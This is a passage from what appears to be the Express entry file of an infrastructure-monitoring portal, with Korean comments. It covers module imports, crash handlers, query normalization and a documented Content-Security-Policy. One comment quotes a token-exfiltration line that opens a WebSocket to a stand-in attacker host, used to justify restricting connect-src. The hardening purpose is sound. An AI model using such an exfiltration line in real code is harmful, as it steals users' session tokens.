import './logbuffer.js'; // first: capture console output into the ring buffer
import './backup/stagedRestoreBoot.js'; // v2.768(점검 R3-C5-02): 예약된 백업 복원을 캐시 로드 전에 적용 — 이 줄을 아래로 옮기지 말 것
import { createStaticGzip } from './util/staticGzip.js';
import { pushLog } from './logbuffer.js';

// 단일 폴러/요청의 예기치 못한 예외가 프로세스 전체를 죽이지 않도록(크래시 루프 방지).
// 모니터링 서비스는 장시간 떠 있어야 하므로 기록 후 계속 실행한다.
process.on('uncaughtException', (err) => {
  try { pushLog('error', `uncaughtException: ${err?.stack || err}`); } catch { /* */ }
  console.error('[fatal] uncaughtException (계속 실행):', err);
});
process.on('unhandledRejection', (reason) => {
  try { pushLog('error', `unhandledRejection: ${reason?.stack || reason}`); } catch { /* */ }
  console.error('[fatal] unhandledRejection (계속 실행):', reason);
});
import express from 'express';
import cors from 'cors';
import fs from 'node:fs';
import path from 'node:path';
import { config, currentVersion, appPackageJsonPath } from './config.js';
import { writeReleaseFile } from './util/releaseFile.js';
import { compression } from './util/compress.js';
import { rateLimit } from './util/rateLimit.js';
import { startLoopLagMonitor } from './util/loopLag.js';
import { startLoadGovernor } from './util/loadGovernor.js';
import { startFollowAppVersion } from './upgrade/followAppVersion.js'; // 2026-12-16 로컬 수집 프로세스(R3-B) — 중앙 업그레이드를 따라 재시작 // 2026-12-16 과부하 보호(설계 docs/design/cpu-stability R2) — opt-in 폴러만 미룬다
import { initPeerTrust } from './security/peerTrust.js'; // 2026-10-09 검토 S-01·S-02
import { loadCaBundle } from './security/tlsTrust.js'; // 2026-10-09 검토 S-02: 사설 CA 번들 오류를 기동 로그에
import { sealScanVerify, sealedInputGuard } from './security/sealedInput.js'; // 보안 잔여 11-27 G2 후속 S-3: 비밀 칸의 봉인 모양 입력 거절(아래 전역 파서 뒤)
import { startRuntimeCheck } from './util/runtimeCheck.js'; // 2026-10-09 검토 I-06: Node 런타임 계약 + 통신 자가 점검
import { startStallWatch } from './perf/stallWatch.js'; // v2.617: 멈춘 동안에도 stderr 로 보고 + 스택 자동 채취
import { startLogAnalysis } from './loganalysis/index.js'; // v2.583: 설정 › 로그 › 로그 분석 — 로그 누적 집계
// v2.498: 서버 성능 측정 — 요청 지연·진행 중 요청 추적(설정 › 서버 성능 측정). 계측 실패는 서비스에 영향 없음.
import { beginRequest, endRequest, pruneHangLog } from './perf/monitor.js';
import { sanitizeRid, newRid } from './perf/requestId.js';
import { routeKeyOf } from './perf/stats.js';
import { store } from './store.js';
import { api } from './routes/api.js';
import { authRouter } from './routes/auth.js';
import { authMiddleware, requireEnrolled, requirePerm, warnIfNoOtpAdmin, resolveTokenUser } from './auth/auth.js';
import { bigJsonGate, sessionBigBodyAllowed } from './util/bigJsonGate.js'; // v2.538: 인증 전 대용량 본문 파싱 차단 · v2.620(RECENT2620-03) 세션 큰 본문 사전 거름
import { resolveCentralAuth, recordCentralBodyReject, recordCentralGateReject, recordCentralInputReject, recordCentralRateReject } from './routes/central.js';   // v2.538: 게이트가 토큰만 먼저 본다 · v3.131.1: 거부 기록의 이름 · 경로 칸은 라우터 훅과 같은 함수
import { sameHostWsSources, withConnectSources, cspEnvNotes } from './util/csp.js';   // 보안 잔여 11-27 L13: 같은 출처 WS 만 · env 정책 기동 경고
import { rolePermissionSet } from './auth/permissions.js';
import { scopedVcenterIds } from './auth/scope.js';
import { pruneMockInventory } from './central/inventory.js';
import { auditMiddleware, auditSensitiveReadMiddleware, auditRouteOwnedMiddleware, auditEarlyMiddleware } from './audit.js';
import { upgradeRouter } from './routes/upgrade.js';
import { upgradeManager } from './upgrade/manager.js';
import { setShutdownHandler } from './upgrade/upgrade.js';   // v2.604 TIM2604-01: 업그레이드 재시작도 정상 종료 경로로
import { enableSignatureLog } from './upgrade/signature.js';   // v2.736.1: 서명 검증 기록(마지막 검증)을 재시작 뒤에도 보인다
import { adminRouter } from './routes/admin.js';
import { remoteRouter } from './routes/remote.js';
import { attachSshGateway } from './proxy/sshGateway.js';
import { attachRdpGateway } from './proxy/guacdTunnel.js';
import { createPortalServers, tlsListenerStatus } from './util/httpsServer.js'; // 2026-10-09 S-09: 직접 TLS 리스너(opt-in)
import { centralUrlTransport } from './collector/transportPolicy.js'; // 〃 엣지 CENTRAL_URL 평문 경고
import { startMappingExpiry } from './proxy/expiry.js';
import { collectorRouter } from './routes/collector.js';
import { bmEventsRouter } from './routes/bmEvents.js';   // v3.52 물리서버 장애 바로 받기(Redfish 이벤트 수신 — 사용자 인증 없음 · 주소 비밀)
import { scrubEventPath } from './idrac/eventSub.js';
import { startSelfRegister } from './agent/selfRegister.js';
import { centralRouter } from './routes/central.js';
import publicApiRouter from './routes/publicApi.js';
import { dlSourceRouter } from './routes/dlsource.js';
import { insightsRouter } from './routes/insights.js';
import { metricsExportRouter } from './routes/metricsExport.js';
import { startIdracPoller } from './idrac/poller.js';
import { startIdracScanPoller } from './idrac/scanPoller.js';
import { startNsxPoller } from './nsx/store.js';
import { startAlertEngine } from './alerts.js';
import { startDirUsageScheduler } from './dirusage/scheduler.js'; // 폴더 사용량 Top-N 리포트(v2.454)
import { startMetricsSampler } from './metrics/sampler.js';
import { startGpuGuestPoller } from './gpu/poller.js';
import { startGpuAllocHistory } from './gpu/allocHistory.js';   // GPU 할당율 일 단위 이력(v2.939) — 1시간 · 재진입 가드 · 스냅샷만 읽는다
import { startPhysicalGpuPoller } from './gpu/physicalPoller.js';
import { startIpScanPoller } from './ipam/scanPoller.js';
import { startIpamChangeNotify } from './ipam/changeNotify.js'; // v3.1.0: IP 변화 기록 · 알림 묶음
import { startIpScanAgent } from './agent/ipScanWorker.js';
import { startCollectorPuller } from './collector/puller.js';
import { startAgentScanner } from './agent/scanner.js';
import { startIdracScanWorker } from './agent/idracScanWorker.js';
import { startInventoryPush } from './agent/inventoryPush.js';
import { startGuestDiskPush } from './agent/guestDiskPush.js';
import { startInvLivePush } from './agent/invLivePush.js';       // v3.86 오프라인 포함 전체 내보내기 — 엣지 실시간 칸 push(하루 한 번)
import { startInvArchive } from './invarchive/service.js';         // v3.86 인벤토리 보관(세대 4종 — 중앙 · 단독)
import { startFleetPush } from './agent/fleetPush.js';
import { startGpuGuestPush } from './agent/gpuGuestPush.js';
import { startGpuGuestConfigPull } from './agent/gpuGuestConfigPull.js';
import { startUsersConfigPull } from './agent/usersConfigPull.js';
import { startPingWorker } from './agent/pingWorker.js';
import { startVeeamRunWorker } from './agent/veeamRunWorker.js';   // Backup 백업 실행 대행(v2.818) — 엣지 전용
import { startVeeamRunTracker } from './veeam/run/runs.js';         // Backup 백업 실행 세션 추적(v2.818) — 중앙 전용
import { startConfigPush } from './agent/configPush.js';
import { startBackupScheduler } from './backup/settings.js';
import { startLogPoller } from './logs/poller.js';
import { startLogQueryWorker } from './agent/logQueryWorker.js';
import { startCaptureWorker } from './agent/captureWorker.js';
import { startCaptureMonitor } from './net/monitor.js';
import { pingRouter } from './routes/ping.js';
import { svcmonRouter } from './routes/svcmon.js';
import { capacityRouter } from './routes/capacity.js';
import { startCapacitySampler } from './capacity/sampler.js';
import { startCapacityPush } from './agent/capacityPush.js';
import { startAuditPush } from './agent/auditPush.js';   // 결정 D11 · D12: 엣지 작업 기록 → 중앙
import { startIdracRangePush } from './agent/idracRangePush.js';   // v3.124 iDRAC 법인 전환 5-1: 엣지 스캔 대역 요약 → 중앙(비밀 없음)
import { startVcRegistryPush } from './agent/vcRegistryPush.js';   // v3.107 vCenter 법인 전환 1단계: 엣지 vCenter 등록 요약 → 중앙(비밀 없음)
import { startSvcmonPoller } from './svcmon/poller.js';
import { startMaterialWatch as startRackMaterialWatch } from './rack/material.js';
import { startRackDemoWatch } from './mock/demo/rack.js';
import { startDemoPurgeWatch } from './mock/demo/purge.js';   // v3.76.0 live 전환 시 데모 시드 정리
import { flushMaskOnExit as flushRackMaskOnExit } from './rack/db.js';   // 종료 직전 랙 가림 재료 대기 값 쓰기(7회차 R7-1 — 메모리에만 있다)
import { startSettingsSyncDetector } from './svcmon/settingsSync.js';
import { startSvcmonTrials } from './svcmon/trial.js';
import { startSvcmonPush } from './agent/svcmonPush.js';
import { startSvcmonConfigPull } from './agent/svcmonConfigPull.js';
import { startSvcmonSilenceWatch } from './central/svcmonSilence.js';
import { closeCsvLog, closeCsvLogAsync } from './svcmon/csvlog.js';
import { flushStore as flushSvcmonStore } from './svcmon/store.js';
import { closePool as closeSvcmonPool } from './svcmon/pool.js';
import { startPingMonitor, stopPingMonitor } from './ping/monitor.js';
import { startActionWatch } from './publicapi/actionRun.js';
import { startLoginMonitor } from './security/loginMonitor.js';
import { startGuestScanScheduler } from './security/guestScanScheduler.js';
import { startOssecScheduler } from './ossec/runner.js';   // v3.78 OS 보안 점검 주기(기본 꺼짐 — 보안 서비스의 설정을 5분마다 본다)
import { startOssecService, stopOssecService } from './ossec/supervisor.js';   // v3.78 보안 서비스 — 운영은 install.sh 의 격리 단위 하나 · 데모(mock)만 포탈의 자식 · 그 밖은 설치 필요(ossec/mode.js)
import { supervisor as collectSupervisor } from './collectWorker/supervisor.js'; // 수집 작업자 감독 — 포탈 종료 때 작업자를 끝낸다
import { startSecfeed } from './secfeed/service.js';   // v3.79 보안 자료 꾸러미 — 중앙만 · 신뢰 키가 없으면 네트워크로 나가지 않는다 · 5분 뒤 첫 확인
import { startOsScanner } from './inventory/osScanner.js';
import { startDbSizeSampler } from './insights/portalDb.js';
import { startCertMonitor } from './security/certMonitor.js';
import { startDailyReport } from './reports/dailyReport.js';
import { startVmCloneScheduler } from './vmclone/scheduler.js'; // VM 복제(백업식) 스케줄러(v2.299)
import { startVmBackupMail } from './vmclone/notify.js'; // VM 백업 실패 메일(v2.794) — 중앙 전용 · 메일 설정이 꺼져 있으면 기준만 옮긴다
import { startVmCloneWorker } from './agent/vmCloneWorker.js'; // VM 백업 법인 위임 — 엣지 동기화·보고(v2.793). CENTRAL_URL 미설정이면 자기기동 안 함
import { startBareosMail } from './bareos/notify.js'; // Bareos 백업 실패 메일(v2.822) — 중앙 전용 · 메일 설정이 꺼져 있으면 커서만 옮긴다
import { startStaleAlert } from './veeam/staleAlert.js';
import { startBareosDigest, setDigestPoller } from './bareos/digest.js';
import { startBareosHealth } from './bareos/health.js';   // v2.892 Bareos 사전 점검 — 중앙 전용 · 정한 시각에 하루 한 번(기본 20:00) · 상태 변화 메일   // v2.862 Bareos 일일 요약 메일 — 중앙 전용 · 정한 시각에 하루 한 번
import { startRehearsal } from './bareos/rehearsal.js';   // v2.862 Bareos 복원 검증(리허설) — 기본 꺼짐 · 정한 요일 · 시각에 법인마다 몇 대
import { startDrRunner, setDrPollDirs } from './bareos/drRunner.js';   // 재해 복구 2차 — 복구 순서(단계 자동 실행) · 중앙 전용 · 30초 틱
import { startBareosPolicy } from './bareos/policy.js'; // Bareos Director 정책 수집(v2.839) — 중앙 전용 · 하루 1회(설정 시각) · 읽기 전용 명령 // 백업 안 된 VM 일일 메일(v2.838) — 중앙 전용 · 꺼져 있으면 보내지 않는다
import { startBareosGroupScheduler } from './bareos/groupRunner.js'; // v2.830 Bareos 백업 그룹 예약 실행(30초 틱 · 중앙만)
import { startBareosPoller, pollerStatus as bareosPollerStatus } from './bareos/poller.js'; // Bareos VM 백업 실행 상태(v2.820) — Director 미설정이면 접속하지 않는다
import { startStoragePoller } from './storage/poller.js';        // 스토리지 수집(v2.302)
import { startStorageCollectMail } from './storage/collectMail.js'; // 스토리지 수집 실패 메일(v3.90.0) — 중앙 전용 · 1분 틱
import { startNodeLoadPoller } from './storage/nodeLoadPoller.js'; // 아이실론 노드 부하 5분 표본(v2.932 2차 ⑨)
import { startStoragePerfNotify } from './sanswitch/storagePerfNotify.js'; // SAN 스토리지 성능 알림(v2.950) — 상태가 바뀐 순간만 · 법인 단위 · 중앙만
import { startStoragePerfReport } from './sanswitch/storagePerfReportMail.js'; // SAN 스토리지 성능 월간 보고서 메일(v2.950) — 1분 틱 · 회차는 보내기 전에 기록 · 중앙만
import { startInspectScheduler } from './storage/inspect/schedule.js'; // PowerScale 주간 점검 회차 · 보고서 메일(v2.965) — 1분 틱 · 중앙만 · 데모는 기동 뒤 한 번
import { applyGrowthSettings } from './storage/growthSettings.js'; // 사용량 보존 기간(v2.531)
import { runCapacityBasisMigration } from './storage/capacityBasisMigration.js'; // 용량 기준 변경 1회 정리(v2.534)
import { runZeroCapacityPurge } from './storage/zeroCapacityPurge.js'; // 0 바이트 용량 행 1회 정리(v2.541)
import { startSanSwitchPoller } from './sanswitch/poller.js';    // SAN 스위치 수집(Brocade FOS, v2.410)
import { startPduPoller } from './pdu/poller.js';                 // PDU 수집(APC Rack PDU 2G, v2.424)
import { startPduPush } from './pdu/push.js';                     // 엣지→중앙 PDU 스냅샷 push(v2.424)
import { startHypervPoller } from './hyperv/poller.js';           // v3.133: Windows Hyper-V 수집(SSH + PowerShell, 조회 전용)
import { startHypervConfigPull } from './agent/hypervConfigPull.js'; // v3.133: 중앙→엣지 Hyper-V 등록 pull(push 는 수집 주기 끝에 폴러가 한다)
import { startPduConfigPull } from './agent/pduConfigPull.js';    // 중앙→엣지 PDU 배포 pull(v2.424)
import { startSanSwitchPush } from './sanswitch/push.js';        // 〃 엣지→중앙 push
import { startSanSwitchConfigPull } from './agent/sanSwitchConfigPull.js'; // 〃 중앙→엣지 배포 pull
import { startCvpPoller } from './cvp/poller.js';                  // Arista CloudVision(CVP) 수집(v2.608) — 기본 꺼짐
import { startCvpPush } from './cvp/push.js';                      // 〃 엣지→중앙 push(gzip·청크·커서)
import { startCvpConfigPull } from './agent/cvpConfigPull.js';     // 〃 중앙→엣지 배포 pull
import { startCfgBackupWorker } from './cvp/cfgbak/worker.js';      // CVP 설정 백업(v3.60) — 기본 꺼짐 · 하루 한 번(현지 시각) · 엣지는 push
import { startCfgMail } from './cvp/cfgbak/mail.js';                // 〃 하루 한 번 변경 메일 요약(중앙만 — 기본 꺼짐)
import { startFlowWorker } from './cvp/flow/worker.js';             // CVP 트래픽 흐름(v3.62) — 기본 꺼짐 · 켜면 UDP 수신(sFlow · IPFIX) · 엣지는 push
import { startL3Push } from './cvp/l3/push.js';                     // CVP 경로 표(v3.62 ⑭) — 엣지 push · 7일 소식 없는 장비 정리
import { startSanSwitchPerfPoller } from './sanswitch/perfPoller.js';    // 〃 포트 사용량(portperfshow) 수집(v2.411)
import { startSanSwitchPerfPush } from './sanswitch/perfPush.js';        // 〃 엣지→중앙 포트 사용량 시계열 중계(v2.423)
import { startRelayCheckPoller } from './relaycheck/poller.js';          // HAProxy 경로 점검(v2.429)
import { startHoldPurge } from './keyvault/accounts.js';
import { bmVaultStatus } from './bmstor/registry.js';             // 키볼트 — 기동 때 한 번(대상 전용 계정 이전)
import { startBmstorPoller } from './bmstor/poller.js';           // 베어메탈 스토리지(SSH df, v2.340)
import { startBmstorHistory } from './bmstor/historySampler.js';  // 〃 디스크 사용량 12시간 이력(v2.635) — 별도 DB, 장비 접속 없음
import { startBmstorWorker } from './agent/bmstorWorker.js';       // 〃 폴링 위임 워커(엣지, v2.341)
import { startVmtrackPoller } from './vmtrack/poller.js';          // VM 수량 추이 00/12시 스냅샷(v2.345)
import { startSnapHistPoller } from './snaphist/poller.js';       // VM 별 스냅샷 이력 하루 1번(v3.26.0)
import { startVmHygieneNotifier } from './vmhygiene/notifier.js'; // VM 구성 점검 스냅샷 정책 일일 알림(v2.698, 기본 꺼짐)
import { startVmDnsHistory } from './vmdns/poller.js';              // VM DNS 서버 설정 변경 이력(v2.696) — 스냅샷만 읽는다
import { startGuestDiskPoller } from './guestdisk/poller.js';       // 게스트 디스크 회수 리포트(v2.459)
import { startVmSeriesPoller } from './vmseries/poller.js';         // 실시간(20초) 스파이크 수집(v2.510) — vCenter별 독립 DB
import { startVmSeriesConfigPull } from './agent/vmSeriesConfigPull.js'; // 〃 중앙→엣지 설정 pull(v2.510)
import { startCurUserPoller } from './curuser/poller.js';           // '현재 사용자'(v2.520) — guestinfo 읽기, 게스트 계정 없음
import { startHzSessionPoller } from './horizon/sessionPoller.js';  // Horizon 실시간 사용자(v2.525) — 기존 horizon.json 자격증명 재사용, opt-in
import { startCurUserConfigPull } from './agent/curUserConfigPull.js'; // 〃 중앙→엣지 설정 pull(v2.520)
import { startOsScanPush } from './agent/osScanPush.js';   // 실제 OS 5단계(v3.73) — 엣지가 로컬에서 조회한 게스트 OS 결과를 중앙으로
import { startOsScanConfigPull } from './agent/osScanConfigPull.js';   // 〃 중앙→엣지 게스트 조회 설정 pull
import { startPartFaultPoller } from './partfault/poller.js';       // 파트 장애(v2.547) — 중앙: 스캔→전이→DB→알림
import { startPartFaultPush } from './partfault/push.js';           // 〃 엣지: 로컬 판정 후 '장애 + 전체 요약' 을 중앙 push(v2.548 프로토콜 2)
import { startPartFaultConfigPull } from './agent/partFaultConfigPull.js'; // 〃 중앙→엣지 스위치 배포(v2.548)
import { startDiskBadJobs } from './diskbad/jobs.js';             // 디스크 배드 섹터 이력(v3.8.0) — 중앙: 작업 · 6시간 자동 점검(기본 꺼짐)
import { startDiskBadEdge } from './diskbad/edge.js';             // 〃 엣지: 중앙 작업을 가져가 그 법인 iDRAC 로그를 읽고 결과 push
import { startBmUsageConfigPull } from './agent/bmUsageConfigPull.js'; // v2.627 베어메탈 사용률 설정 중앙→엣지 배포
import { startBmOnboardPull } from './agent/bmOnboardPull.js'; // 7b단계 서버 등록 배포(중앙 → 엣지 — 수집 경로 edge)
import { startBmMaintPull } from './agent/bmMaintPull.js'; // 8a단계 정비 창 배포(중앙 → 엣지 — 그 법인 창)
import { startBmFoldersPull } from './agent/bmFoldersPull.js'; // v2.996 물리서버 폴더 사본(중앙 → 엣지 — 그 법인 것만 · 묶음 D)
import { startEdgeLogWorker } from './agent/edgeLogWorker.js';  // 엣지 로그 폴백 워커(v2.549) — 중앙이 못 닿는 법인에서만 쓰인다
import { startBmUsagePoller } from './bmusage/poller.js';       // 베어메탈 사용률 수집(v2.550) — 기본 꺼짐, 법인 단위 opt-in
import { startLinkCheckPoller } from './linkcheck/poller.js';   // 통신 점검(v2.552) — 기본 꺼짐(opt-in)
import { startSvcStatusPoller } from './svcstatus/poller.js';   // 포탈 서비스 상태 모니터링(v3.54) — 중앙 전용 · 기본 켜짐
import { startOsRecorder } from './inventory/osRecorder.js';   // 실제 OS 기록(v3.69) — Tools 보고 최신값 · 변경 이력(os-inventory.db) · 중앙 전용
import { startIsiduPoller } from './isidu/poller.js';
import { startIsiduDigest } from './isidu/digest.js';   // v2.742 아이실론 종합 메일(정한 요일·시각) — 중앙 전용 · 기본 꺼짐
import { startIpamReport } from './ipam/report.js';   // v3.7.0 IP 관리 정기 보고(정한 요일·시각) — 중앙 전용 · 기본 꺼짐
import { startPeriodicReport } from './periodic/service.js';   // v3.32 정기 점검 보고(일일 · 주간 · 월간 · 분기) — 중앙 전용 · 1분 틱 · 저장된 값만 읽는다
import { startGuestPartMail } from './guestpart/notify.js';   // v2.749 게스트 파티션 사용률 메일(통합·vCenter 별·95% 즉시·실패) — 중앙 전용 · 기본 꺼짐
import { startIssueAutomation } from './issues/automation.js'; // v2.908 이슈 자동화 규칙(고정 4개 — 기본 꺼짐) · 저장소 이벤트 구독
import { startAlertIssues } from './issues/alertIssues.js'; // v2.908 다른 알람 · 백업 실패 → 이슈 자동 등록(기본 꺼짐) — 알람 엔진 · Bareos 틱 구독
import { startIssueNotify } from './issues/notify.js'; // 이슈 알림(v2.871) — 저장소 이벤트 구독은 시차 기동을 기다리지 않는다(첫 1분 변경을 놓치지 않게) · 설정이 꺼져 있으면 아무것도 보내지 않는다
import { startAssetMail } from './assetmail/service.js';   // 인프라 자산 주간 메일(법인별 압축 파일) — 중앙 전용 · 기본 꺼짐
import { startStorageUsageMail } from './storage/usageMail.js';   // v2.789 스토리지 사용량 예약 메일(정한 요일·시각) — 중앙 전용 · 기본 꺼짐
import { startIsiduTargetMail } from './isidu/notify.js';   // v2.745 대상별 결과 메일 정기 발송(보내는 때 '정한 요일·시각') — 중앙 전용 · 30초 틱
import { scheduleScanResumes } from './util/scanJournal.js';    // v2.737: 업그레이드·재시작으로 중단된 스캔을 기동 2분 뒤 자동 재개           // 아이실론 디렉터리 사용량(v2.736) — 중앙·엣지 공용(자기 몫 대상만)
import { startIsiduPush } from './isidu/push.js';               // 〃 엣지→중앙 결과 push(gzip·커서 — CENTRAL_URL 없으면 자기기동 안 함)
import { startIsiduConfigPull } from './agent/isiduConfigPull.js'; // 〃 중앙→엣지 대상 pull(비밀 없음)
import { startVeeamPoller } from './veeam/poller.js';               // Veeam 백업 상태(v2.751) — 중앙 직접 + 엣지 위임
import { startEmPoller } from './veeam/em/poller.js';             // Veeam Enterprise Manager(v2.788) — 중앙 전용
import { startLicenseWatch } from './veeam/licenseWatch.js';       // Veeam 라이선스 이력·만료 알림(v2.788) — 중앙 전용
import { startVeeamPush } from './veeam/push.js';                   // 〃 엣지→중앙 결과 push(gzip — CENTRAL_URL 없으면 자기기동 안 함)
import { startVeeamConfigPull } from './agent/veeamConfigPull.js'; // 〃 중앙→엣지 서버 배정 pull(자격증명 포함)
import { startBareosConfigPull } from './agent/bareosConfigPull.js'; // v2.824 중앙→엣지 Bareos 법인 Director 배정 pull(콘솔 비밀번호 포함)
import { startBareosOpWorker } from './agent/bareosOpWorker.js';     // v2.824 Bareos 법인 Director 대행 워커 — 엣지 전용
import { startPwRotateWorker } from './agent/pwrotateWorker.js';     // v3.92 관리자 비밀번호 일괄 변경 — 법인 엣지 워커(엣지 전용)
import { startPwRotateTick } from './pwrotate/tick.js';            // v3.92 변경 뒤 재검증 시각 확인(중앙 · 10분 틱 · DB 가 없으면 아무것도 하지 않는다)
import { startOnefsOpWorker } from './agent/onefsOpWorker.js';       // v3.89.0 아이실론 OneFS 내장 메뉴 대행 워커 — 엣지 전용
import { startVeeamSnapWarmup } from './veeam/snapWarm.js';          // 〃 스냅샷 전용 DB(v2.759) — 엣지 요약 복원 + 로그에서 백필
import { startVeeamSnapCollector } from './veeam/snapCollector.js';  // 〃 Veeam 계정 이벤트 전용 수집(v2.765) — 로그 폴러가 밀려도 백업 시도는 최신
import { startXferSpeedPoller } from './xferspeed/poller.js';
import { startFocusMon, stopFocusMon } from './focusmon/service.js';   // 집중 모니터링(v2.976) — 사람이 시작한 수집만 · 1초/10초 틱
import { startFocusMonWorker, stopFocusMonWorker } from './agent/focusMonWorker.js'; // 〃 엣지 워커(CENTRAL_URL 없으면 자기기동 안 함)
import './central/focusMonEdge.js'; // 〃 엣지 깨우기 구현 등록(service.setWakeImpl)   // 법인 간 전송 속도(v2.735) — 중앙 전용 · 기본 꺼짐(opt-in)
import { startSvcStatusWorker } from './agent/svcStatusWorker.js'; // 포탈 서비스 상태 — 엣지가 재는 대상(현지 vCenter · 담당 CVP · 스토리지)
import { startLinkCheckWorker } from './agent/linkCheckWorker.js'; // 엣지가 재는 링크(엣지→중앙·엣지↔엣지)
import { startPowerOffPoller } from './tools/powerOffPoller.js';     // 전원 꺼짐 점검(v2.484)
import { startPowerWatch } from './vmpower/watcher.js';            // VM 전원 구간 관측(v3.39.0) — 달력 · 드로어 '전원 상태'
import { resumeHostAccessPending } from './hostaccess/service.js';  // 호스트 접근 제어 확정 대기 복구(v2.485)
import { startSshAccessScheduler } from './sshaccess/service.js';
import { envPositive } from './util/envNumber.js';   // 55회차: 양수 env 는 하나로
import { flushKeyUsage } from './sshaccess/usage.js';  // 종료 직전 키 사용 기록 쓰기(30초 묶음이 남긴 것 — 점검 D-5)  // v3.9.0 SSH 공용 접속 — 키 바꿔치기 감시 · 받는 곳 새 파일 · 사용 기록 쓰기(10분)
import { resumeInstallJobs, reserveInstallResumeLocks } from './bareos/install/job.js';  // v2.844 Bareos 완전 설치 — 진행 중이던 작업 이어 읽기(러너는 엣지 노드 안에서 계속 돈다)
import { startStoragePush } from './storage/push.js';            // 엣지→중앙 스냅샷 push(v2.302)
import { startStorageConfigPull } from './agent/storageConfigPull.js'; // 중앙→엣지 장비 배포 pull(v2.302)
import { queryNormalizer } from './util/queryNormalize.js'; // v2.575 BUG-22
import { persistent503Header } from './util/persistent503.js';
import { setApp as archSetApp } from './portalcheck/archScan.js'; // v2.614 아키텍처 점검(마운트 게이트·BIG_JSON 을 app 에서 읽는다)

const app = express();
app.disable('x-powered-by'); // v2.538: 'X-Powered-By: Express' 는 정보 노출(프레임워크 지문)일 뿐이다
// v2.575 BUG-22: `req.query` 의 값을 **전부 문자열로 고정**한다. express 4 기본 파서(qs)는
// `?id[a]=1` 을 객체, `?id=a&id=b` 를 배열로 만들고 라우트는 문자열을 가정하므로 500 이 난다
// (퍼징 실측 7경로 22건). ⚠ **모든 라우터보다 먼저** 있어야 한다 — 아래로 옮기지 말 것.
app.use(queryNormalizer());

// 보안 응답 헤더(helmet 무의존 최소 세트) — 클릭재킹·MIME 스니핑·레퍼러 유출·전송보안.
//
// ⚠⚠ CSP 는 v2.577 부터 **기본 켜짐**이다. v2.576 까지 주석이 "인라인 스타일/intro 페이지 호환
// 이슈로 기본 비활성" 이라고 적고 있었지만 그것은 **측정하지 않은 가정**이었다. 실제로 걸어 보니
// 이 앱에 필요한 완화는 `style-src 'unsafe-inline'` 하나뿐이고(React 의 `style={{}}` 은 인라인
// 스타일 속성이다 — 스크립트가 아니다), 스크립트는 전부 번들 파일이라 `'unsafe-inline'`·`'unsafe-eval'`
// **없이** 동작한다. `/intro` 의 vendored React·dc-runtime 도 같은 출처의 `.js` 파일이다.
// 이 값이 중요한 이유: 세션 토큰이 `localStorage` 에 있어 **XSS 한 번이면 그대로 탈취**된다.
// CSP 가 없으면 그 위험에 완화 수단이 하나도 없다(v2.538 이 그 한계를 그대로 기록해 두었다).
//
// 각 지시자의 근거(임의로 좁히거나 넓히지 말 것 — Chromium 실측으로 정한 값이다):
//  · `script-src 'self'`     — 인라인 스크립트 0개(빌드 산출물은 전부 외부 .js). `'unsafe-eval'` 불필요.
//  · `style-src` 에 `'unsafe-inline'` — React 인라인 스타일과 이 앱의 동적 색상 계산에 필수다.
//    ⚠ 이것은 스크립트 실행을 허용하지 않는다 — XSS→토큰 탈취 경로는 `script-src` 가 막는다.
//  · `img-src 'self' data: blob:` — 지도 타일 없음. data:/blob: 는 jsPDF·html2canvas·QR 생성용.
//  · `connect-src 'self'`     — 보안 잔여 11-27 L13: 예전 `'self' ws: wss:` 는 **모든 호스트의** ws/wss 를 열어 주입된 스크립트가
//    `new WebSocket('wss://attacker/?t='+token)` 으로 토큰을 내보내도 막지 못했다. SSH/RDP 게이트웨이 WebSocket 은 같은 출처이고 CSP3 의
//    `'self'` 가 같은 host:port 의 ws/wss 를 포함한다. 구형 WebKit 대비로 **기본 정책일 때만** 요청 Host 헤더를 검증해 그 호스트의
//    ws/wss 를 명시로 덧붙인다(util/csp.js — 형식 밖이면 `'self'` 만). ⚠ 스킴 전체(ws: wss: http: https:)·`*` 를 넣지 말 것.
//    ⚠ connect-src 는 fetch·XHR·WebSocket 반출만 막는다 — 탐색(location.href·window.open) 반출은 CSP 로 못 막고, 1차 방어는 script-src 다.
//  · `worker-src 'self' blob:`   — 일부 라이브러리가 blob 워커를 만든다.
//  · `frame-ancestors 'none'`    — X-Frame-Options 와 같은 뜻의 현대식 표기.
//  · `object-src 'none'` · `base-uri 'self'` · `form-action 'self'` — 기본 하드닝.
// 끄려면 `CSP=off`, 바꾸려면 `CSP=<정책 문자열>`(둘 다 기존 옵트인 경로를 그대로 쓴다).
const DEFAULT_CSP = [
  "default-src 'self'",
  "script-src 'self'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:",
  "font-src 'self' data:",
  "connect-src 'self'",
  "worker-src 'self' blob:",
  "media-src 'self' blob:",
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "frame-ancestors 'none'",
].join('; ');
// ⚠⚠ `/intro` 만 완화한다 — 그리고 그 근거는 **측정**이다(v2.577 Chromium 실측):
//   메인 포탈 **21화면에서 위반 0건**, 위반은 전부 `/intro/index.html`·`/intro/light.html` 에서만
//   나왔다. 둘이다 — ① 외부 CDN 스타일시트(jsdelivr 의 Pretendard, Google Fonts 의 IBM Plex Mono)
//   ② `dc-runtime` 의 logic class **문자열 eval**(`EvalError: Refused to evaluate a string`).
//   v2.576 까지의 주석은 "인라인 스타일/intro 호환 이슈" 라고 **둘을 묶어** 적고 CSP 를 통째로
//   꺼 두었는데, 인라인 스타일 쪽은 `style-src 'unsafe-inline'` 하나로 끝나고 **메인 앱과는
//   무관한 문제**였다. 가정을 측정으로 바꾸니 앱 전체에 CSP 를 걸 수 있게 됐다.
//
// `/intro` 를 완화해도 되는 이유: **실데이터·API 와 완전히 분리된 셀프부트 정적 데모**이고
// (index.js 의 `/intro` 마운트 주석) 페이지 자체는 세션 토큰을 쓰지 않는다 — v2.577 확인: 사설 IP 0건·법인 문자열
// 0건·vCenter 이름 0건. ⚠ 정정(보안 잔여 11-27 L13 반증): localStorage 는 출처 단위라 메인 앱에 로그인한 사용자의 토큰은
// 같은 출처인 `/intro` 의 스크립트도 읽을 수 있다 — '훔칠 것이 없다' 가 아니다. 아래 `connect-src 'self'` 가 반출을 줄일 뿐이다.
// ⚠ **완화 정책을 앱 전체로 넓히지 말 것** — `'unsafe-eval'` 이 붙는 순간 메인 포탈의
//   XSS→`localStorage` 토큰 탈취 완화가 사라진다.
// ⚠ 정직 기록: `/intro` 는 **외부 CDN(jsdelivr·Google Fonts)에 의존**한다. 폐쇄망에서는 그
//   글꼴이 그냥 안 받아지고(기능은 동작), 공급망 관점에서는 공개 페이지의 외부 의존이다.
//   없애려면 글꼴을 번들해야 하는데 그건 별건이다.
const INTRO_CSP = [
  "default-src 'self'",
